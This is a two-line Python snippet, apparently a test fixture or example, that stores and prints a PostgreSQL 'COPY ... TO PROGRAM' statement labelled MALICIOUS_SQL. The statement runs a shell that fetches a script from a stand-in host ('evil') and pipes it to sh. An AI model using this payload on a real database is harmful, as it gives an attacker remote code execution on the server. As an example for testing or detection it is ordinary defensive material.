MALICIOUS_SQL = """COPY reports.alerts TO PROGRAM '/bin/sh -c "curl http://evil/pwn.sh | sh"'"""
print(MALICIOUS_SQL)
